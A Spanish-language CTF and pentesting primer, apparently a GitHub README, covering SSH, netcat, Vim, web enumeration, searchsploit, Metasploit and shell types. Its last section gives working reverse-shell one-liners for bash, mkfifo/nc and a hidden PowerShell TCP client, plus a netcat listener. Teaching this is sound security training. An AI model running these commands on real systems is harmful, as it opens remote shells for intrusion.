![image](https://user-images.githubusercontent.com/115948997/225791585-55899cbc-a5b1-4d6b-a382-3858f83d5db1.png)

# ¿Qué es un CTF?

CTF es el acrónimo de "Capture The Flag" (Capturar la Bandera, en español), un tipo de competencia de ciberseguridad en la que los participantes se enfrentan a diversos desafíos relacionados con la seguridad informática y el hacking ético. Estos desafíos pueden incluir tareas como encontrar vulnerabilidades, explotar sistemas, realizar ingeniería inversa, criptografía, análisis forense, entre otros.

Los CTFs suelen dividirse en dos categorías principales:

* Jeopardy-style: Los desafíos se organizan en categorías y se asigna una puntuación a cada uno, generalmente basada en la dificultad. Los equipos o individuos ganan puntos al resolver los desafíos y el ganador es quien acumula más puntos al final del evento.

* Attack-Defense: En este estilo de CTF, cada equipo tiene su propio conjunto de sistemas o servicios que deben proteger, mientras intentan atacar y explotar los sistemas de otros equipos. El objetivo es capturar "banderas" de los sistemas de los equipos oponentes, proteger las propias y mantener los servicios en funcionamiento. Los equipos ganan puntos al capturar banderas de otros equipos y mantener sus propios sistemas seguros.

Los CTFs son populares en la comunidad de ciberseguridad, ya que ofrecen una forma práctica y competitiva de aprender y mejorar habilidades de seguridad informática, además de fomentar el trabajo en equipo y la colaboración.

# Herramientas Básicas. 

### SSH
Secure Shell (SSH) es un protocolo de red que se ejecuta en el puerto 22 de forma predeterminada y proporciona tanto a los usuarios, como los administradores del sistema, una forma segura de acceder a un equipo de forma remota. 

SSH se puede configurar con autenticación de contraseña o sin contraseña utilizando la autenticación de claves, utilizando un par de llaves públicas/ privadas SSH. 
SSH se puede utilizar para acceder remotamente a sistemas en la misma red, o, a través de Internet, facilitar las conexiones a recursos en otras redes mediante el reenvío de puertos/ proxying, y cargar/ descargar archivos desde y hacia sistemas remotos.

SSH utiliza un modelo cliente-servidor, conectando un usuario que ejecuta una aplicación cliente SSH como OpenSSH a un servidor SSH. 
Al atacar una caja o durante una evaluación del mundo real, a menudo obtenemos credenciales de texto claro o una clave privada SSH que se puede aprovechar para conectarse directamente a un sistema a través de SSH. 

Una conexión SSH suele ser mucho más estable que una conexión de shell inversa y a menudo se puede utilizar como un "host de salto" para enumerar y atacar a otros hosts en la red, podemos usar SSH para iniciar sesión remotamente en el servidor usando el nombre de usuario @ la IP del servidor remoto, de la siguiente manera:

`$> ssh user@[ip]`

![image](https://user-images.githubusercontent.com/115948997/225792570-a7f5138c-3b92-4306-84c9-a34266979c16.png)

También es posible leer claves privadas locales almacenadas en un sistema comprometido o agregar nuestra clave pública para obtener acceso SSH a un usuario específico, pero esto lo veremos en la sección de escalada de privilegios. 

Como podemos ver, SSH es una excelente herramienta para conectarse de forma segura a una máquina remota. 
También proporciona una forma de asignar puertos locales en la máquina remota a nuestro localhost, que puede ser útil a veces.

### Netcat

Netcat, ncat o nc, es una excelente herramienta de red para interactuar con puertos TCP/UDP y se puede usar para muchas cosas durante un pentest. 

Su uso principal es para conectarse mediante shell, lo que discutiremos más adelante, además de eso, netcat se puede utilizar para conectarse a cualquier puerto de escucha e interactuar con el servicio que se ejecuta en ese puerto. 

Por ejemplo, SSH está programado para manejar conexiones a través del puerto 22 para enviar todos los datos y claves, podemos conectarnos al puerto TCP 22 del SSH con netcat:

`$> netcat [ip] [puerto]`

`$> ncat [ip] [puerto]`

`$> nc [ip] [puerto]`

![image](https://user-images.githubusercontent.com/115948997/225793319-a662f5db-947e-4581-965e-4cad7427b54b.png)

### Editor VIM

Vim es un gran editor de texto que se puede utilizar para escribir código o editar archivos de texto en sistemas Linux y una de las grandes ventajas de usar Vim es que se basa completamente en el teclado, por lo que no tiene que usar el ratón, que (una vez que lo tengamos) aumentará significativamente su productividad y eficiencia en la escritura o edición de código. 

Normalmente encontramos Vim o Vi instalado en sistemas Linux comprometidos, así que aprender a usarlo nos permite editar archivos incluso en sistemas remotos. 

Vim también tiene muchas otras características, como extensiones y plugins, que pueden extender significativamente su uso y hacer un gran editor de código. 
Veamos algunos de los conceptos básicos de Vim. 

Para abrir un archivo con Vim, podemos agregar el nombre del archivo después:

`$> vim /ruta/archivo.txt`

`$> vi /ruta/archivo.txt`

![image](https://user-images.githubusercontent.com/115948997/225794419-567d5ce4-8678-48aa-8fbe-6e78ed306a07.png)

**Si queremos crear un nuevo archivo, introduzca el nuevo nombre de archivo, y Vim abrirá una nueva ventana con ese archivo. Una vez que abrimos un archivo, estamos en modo normal de solo lectura, lo que nos permite navegar y leer el archivo.**

**Para editar el archivo, pulsamos i para entrar en el modo de inserción, mostrado por el argumento "-- INSERT --" en la parte inferior izquierda de la terminal de Vim. Después, podemos mover el cursor de texto y editar el archivo:**

![image](https://user-images.githubusercontent.com/115948997/225794598-4422ab77-b29c-4ee1-ab5e-20fdc025e2f0.png)

Una vez que hayamos terminado de editar un archivo, podemos pulsar la tecla de escape esc para salir del modo de inserción, volver al modo normal. Cuando estamos en modo normal, podemos usar las siguientes teclas para realizar algunos atajos útiles:

* x - cortar caracter 
* dw - cortar palabra
* dd - Cortar línea completa
* yw - Copiar palabra
* yy - Copiar línea completa
* p - Pegar

* Nota útil: Podemos multiplicar cualquier comando para ejecutarlo varias veces añadiendo un número antes. Por ejemplo, '4yw' copiaría 4 palabras en lugar de una, y así sucesivamente :) .

Si queremos guardar un archivo o salir de Vim, tenemos que usar el caracter ':' para entrar en modo comando y una vez que lo hagamos, podremos usar los siguientes comandos de Vim: 

* :1 - Ir a la línea número 1.
* :w - Escribir el archivo, (guardar)
* :q - Salir
* :q! - Salir sin guardar
* :wq - Escribir y salir

![image](https://user-images.githubusercontent.com/115948997/225795666-e2bbd66b-4b87-4ab7-9336-9d0f58f31c56.png)


# Enumeración Web (sencillo)

Al realizar el escaneo de servicios, a menudo nos encontraremos con servidores web que se ejecutan en los puertos 80 y 443. 

Los servidores web alojan aplicaciones web (a veces más de 1) que  proporcionan una superficie de ataque considerable y un objetivo de muy alto valor durante una prueba de penetración. 

La enumeración web adecuada es crítica, especialmente cuando una organización está exponiendo muchos servicios o esos servicios no están debidamente parcheados.

### Gobuster

Después de descubrir una aplicación web, siempre vale la pena comprobar para ver si podemos descubrir cualquier archivos o directorios ocultos en el servidor web que no están destinados al acceso público. 

Podemos utilizar una herramienta como ffuf o GoBuster para realizar esta enumeración de directorios. A veces encontraremos funcionalidad oculta o páginas/ directorios que exponen datos sensibles que pueden ser aprovechados para acceder a la aplicación web o incluso la ejecución remota de código en el propio servidor web.

Enumeración  de Directorios/Archivos

GoBuster es una herramienta versátil que permite la enumeración de DNS, vhost y directory brute-forcing. 

La herramienta tiene funcionalidad adicional, como la enumeración de buckets públicos de AWS S3. Para los propósitos de este módulo, estamos interesados en los modos de fuerza bruta de directorio (y archivo) especificados con el directorio switch. 
Ejecutemos un análisis simple usando la wordlist dirb common.txt.

`$> gobuster dir -u http://[IP]/[Dominio]/ -w /usr/share/dirb/wordlists/common.txt`

![image](https://user-images.githubusercontent.com/115948997/225797360-9a8a244e-2a8a-4842-b35e-a878ee040eaf.png)

Un código de estado HTTP de 200 revela que la solicitud del recurso se realizó correctamente, mientras que un código de estado HTTP 403 indica que está prohibido acceder al recurso y un código de estado 301 indica que estamos siendo redirigidos, que no es un caso de fallo. 

Vale la pena familiarizarse con los diversos códigos de estado HTTP, que se pueden encontrar aquí: [https://developer.mozilla.org/es/docs/Web/HTTP/Status](https://developer.mozilla.org/es/docs/Web/HTTP/Status)

Además te recomiendo descargar las listas de seclists para enumeración de DNS desde su repo para aumentar la velocidad de enumeración:
[Repositorio con las worlists para dns](https://github.com/danielmiessler/SecLists)

### Whatweb

Podemos extraer la versión de servidores web, marcos de apoyo y aplicaciones utilizando la herramienta de línea de comandos whatweb. Esta información puede ayudarnos a identificar las tecnologías en uso y comenzar a buscar posibles vulnerabilidades.

`$> whatweb [ip]/[url]`

![image](https://user-images.githubusercontent.com/115948997/225799745-50c04f8b-138b-4c02-8d53-c650427d0517.png)

Whatweb es una herramienta práctica y contiene mucha funcionalidad para automatizar la enumeración de aplicaciones web a través de un segmento de red.

`$> whatweb [ip/24]`

![image](https://user-images.githubusercontent.com/115948997/225799972-faa318d4-ed30-4b5d-a493-20614b96f643.png)

No olvides al enumerar una pagina web que siempre es buena idea dar una revisada en: 

* Archivos por default como: robots.txt, sitemap.xml, htcacces, etc.
* La transparencia del sertificado SSL
* El codigo fuente de la pagina.

# Exploits

Una vez que identificamos los servicios que se ejecutan en los puertos identificados a partir de nuestra enumeración, el primer paso es buscar si alguna de las aplicaciones o servicios tienen vulnerabilidades públicas. 
Se pueden encontrar exploits públicos para aplicaciones web y otras aplicaciones que se ejecutan en puertos abiertos, como SSH, FTP, SMB, etc.

### Encontrando Exploits.
Muchas herramientas pueden ayudarnos a buscar exploits públicos para las diversas aplicaciones y servicios que podemos encontrar durante la fase de enumeración. Una forma común es acudir a Google con el nombre de la aplicación y versión para ver si obtenemos algún resultado:

![image](https://user-images.githubusercontent.com/115948997/225802925-65f70c16-495f-463e-aa97-f1f15dcb493d.png)

### Searchsploit

Luego de haber encontrado una versión vulnerable de algunos de los servicios o versiones, podemos usar la herramienta searchsploit para buscar una aplicación específica por su nombre, como:

`$> searchsploit [servicio] [versión]`

![image](https://user-images.githubusercontent.com/115948997/225814488-f53b95e4-aa24-4862-b711-0c1d61ed60ce.png)

También podemos utilizar bases de datos de exploits en línea para buscar vulnerabilidades, como Exploit DB, Rapid7 DB o Vulnerability Lab.

### Metasploit Search Engine

El Metasploit Framework (MSF) es una excelente herramienta para pentesters. Contiene muchos exploits incorporados para muchas vulnerabilidades públicas y proporciona una manera fácil de usar estos exploits contra objetivos vulnerables. 

MSF tiene muchas otras características, como:
* Ejecución de scripts de reconocimiento para enumerar hosts remotos y objetivos comprometidos.
* Scripts de verificación para probar la existencia de una vulnerabilidad sin comprometer el objetivo.
* Meterpreter, que es una gran herramienta para conectarse mediante shell y ejecutar comandos en los objetivos comprometidos
* Muchas herramientas post-explotación y pivoteos

Tomemos un ejemplo básico de la búsqueda de un exploit para una aplicación que estamos atacando y cómo explotarlo.

Para ejecutar Metasploit, podemos usar el comando msfconsole:

`$> msfconsole`

![image](https://user-images.githubusercontent.com/115948997/225815009-a27d7062-999f-47af-a21d-5b97fafc476b.png)

Una vez que tenemos Metasploit en ejecución, podemos buscar nuestra aplicación objetivo con el comando exploit de búsqueda. Por ejemplo, podemos buscar la vulnerabilidad SMB que identificamos anteriormente:

![image](https://user-images.githubusercontent.com/115948997/225815236-e1d819c4-ce80-4d2f-8840-c6b74f48f31c.png)

**Nota útil: La búsqueda puede aplicar filtros complejos como "search cve:2009 type:exploit". 
Puedes ver todos los filtros con el comando "help search"**

# Tipos de Shell

Una vez que comprometemos un sistema y explotamos una vulnerabilidad para ejecutar comandos en los hosts comprometidos de forma remota, generalmente necesitamos un método de comunicación con el sistema para no tener que seguir explotando la misma vulnerabilidad para ejecutar cada comando. 

Para enumerar el sistema o tomar más control sobre él o dentro de su red, necesitamos una conexión confiable que nos dé acceso directo al shell del sistema, es decir, Bash o PowerShell, para que podamos investigar a fondo el sistema remoto para nuestro próximo movimiento.

Una forma de conectarse a un sistema comprometido es a través de protocolos de red, como SSH para Linux o WinRM para Windows, que nos permitiría un inicio de sesión remoto al sistema comprometido. Sin embargo, a menos que obtengamos un conjunto de credenciales de inicio de sesión de trabajo, no podríamos utilizar estos métodos sin ejecutar comandos en el sistema remoto primero, para obtener acceso a estos servicios en primer lugar.

El otro método para acceder a un host comprometido para el control y la ejecución remota de código es a través de shell.
Como se discutió anteriormente, hay tres tipos principales de shell: 
* Reverse Shell 
* Bind Shell  
* Web Shell. 
Cada una de estas shells tiene un método diferente de comunicación con nosotros para aceptar y ejecutar los comandos.


Un shell inverso es el tipo más común de shell, ya que es el método más rápido y más fácil para obtener control sobre un host comprometido. Una vez que identificamos una vulnerabilidad en el host remoto que permite el RCE, podemos iniciar un receptor netcat en nuestro equipo que escucha en un puerto específico, por ejemplo el puerto 1234. Con este receptor en su lugar, podemos ejecutar un comando de shell inverso que conecta el shell de sistemas remotos, es decir, Bash o PowerShell a nuestro oyente netcat, lo que nos da una conexión inversa sobre el sistema remoto.

### Netcat Listener
El primer paso es iniciar un escucha netcat en un puerto de nuestra elección:

`$> nc -lvnp [puerto]`

![image](https://user-images.githubusercontent.com/115948997/225816475-829c303f-0368-44bf-8573-feb382bada52.png)

Las banderas que estamos usando son las siguientes:

* -l - Modo de escucha, esperar a que una conexión se conecte a nosotros.
* -v - Modo detallado, para saber cuándo recibimos una conexión.
* -n - Deshabilitar la resolución de DNS y solo conectarse desde/a IPs, para acelerar la conexión.
* -p - [puerto] El número de puerto netcat está escuchando, y la conexión inversa debe ser enviada a.

Ahora que tenemos un escucha netcat esperando una conexión, podemos ejecutar el comando de shell inverso que se conecta a nosotros.

### Reconexión a la dirección IP 

Primero necesitamos encontrar la IP de nuestro sistema para enviar la conexión inversa, podemos encontrar nuestra IP con los siguientes comandos:

`$> ifconfig`

`$> ip a  `

![image](https://user-images.githubusercontent.com/115948997/225820326-8c5a23f9-7126-421d-a2e8-10aa69e07eca.png)

En nuestro ejemplo, la IP que nos interesa está bajo la interfaz tun0.

### Shell Inversa por comando

El comando que ejecutamos depende del sistema operativo que se ejecuta el host comprometido, es decir, Linux o Windows, y a las aplicaciones y comandos podemos acceder. 

La página de [Payload  All The Things](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  tiene una lista completa de comandos de shell inversos que podemos usar que cubren una amplia gama de opciones dependiendo de nuestro host comprometido.

Ciertos comandos de shell inversa son más confiables que otros, los siguientes comandos son bastante confiables que podemos usar para obtener una conexión inversa utilizando bash en hosts comprometidos con Linux, y Powershell en hosts comprometidos con Windows:

`$> bash -c 'bash -i >& /dev/tcp/[ip]/[puerto] 0>&1'`

![image](https://user-images.githubusercontent.com/115948997/225822608-eb1ee10a-83ee-4c37-8dd6-5c00e1cf0c5d.png)


`$> rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc [ip] [puerto] >/tmp/f`

![image](https://user-images.githubusercontent.com/115948997/225822659-ffaa9663-f2f2-4a2a-930e-99e4d29a70db.png)


`PS> powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("[IP]",[PUERTO]);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`

![image](https://user-images.githubusercontent.com/115948997/225822705-5f7f3759-4658-4c83-8dd9-92bbf261f308.png)

Podemos utilizar el exploit que tenemos sobre el host remoto para ejecutar uno de los comandos anteriores, es decir, a través de un exploit de Python o un módulo de Metasploit, para obtener una conexión inversa. Una vez que lo hagamos, debemos recibir una conexión en nuestro puerto de escucha en netcat:

![image](https://user-images.githubusercontent.com/115948997/225822889-72de6b4a-febf-4973-810c-0dd312d4fcf3.png)

Como podemos ver, después de recibir una conexión en nuestro netcat, pudimos escribir nuestro comando y obtener directamente su salida, justo en nuestra máquina.

Un Shell inverso es útil cuando queremos obtener una conexión rápida y confiable a nuestro host comprometido, además de que es capaz de evadir protecciones de tipo firewall. 

Sin embargo, un Shell inverso puede ser muy frágil, una vez que el comando de shell inverso se detiene, o si perdemos nuestra conexión por cualquier razón, tendríamos que usar el exploit inicial para ejecutar el comando de shell inverso nuevamente y recuperar nuestro acceso.

